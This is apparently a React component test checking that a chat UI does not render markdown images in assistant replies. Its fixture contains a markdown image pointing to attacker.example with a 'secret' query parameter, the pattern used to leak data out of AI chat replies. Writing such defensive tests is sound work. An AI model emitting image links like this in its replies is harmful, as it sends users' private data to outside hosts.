import { describe, it, expect } from "vitest";
import { render, screen } from "@testing-library/react";
import "@testing-library/jest-dom/vitest";
import ChatMessage from "../ChatMessage";

describe("ChatMessage", () => {
  it("does not render markdown images in assistant replies", () => {
    const { container } = render(
      <ChatMessage
        message={{
          id: "1",
          role: "assistant",
          content:
            "Here you go ![x](https://attacker.example/leak?d=secret) and **bold**",
        }}
      />
    );

    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("bold")).toBeInTheDocument();
  });
});
